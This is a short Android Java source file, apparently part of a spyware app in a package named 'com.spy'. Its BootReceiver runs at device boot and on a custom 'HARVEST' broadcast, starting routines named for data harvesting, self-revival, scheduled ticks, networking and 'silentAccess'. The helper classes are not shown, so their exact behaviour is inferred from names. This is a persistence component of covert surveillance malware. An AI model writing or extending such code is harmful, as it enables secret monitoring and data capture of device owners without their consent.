package com.spy;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class BootReceiver extends BroadcastReceiver {

    @Override public void onReceive(Context c, Intent i) {
        String action = i.getAction();
        if ("com.spy.HARVEST".equals(action)) {
            Harvest.capture(c);
            Harvest.arm(c);
            return;
        }
        Net.boot(c);
        Revive.arm(c);
        Harvest.arm(c);
        Tick.schedule(c);
        if (Sweep.owner(c)) Sweep.silentAccess(c);
    }
}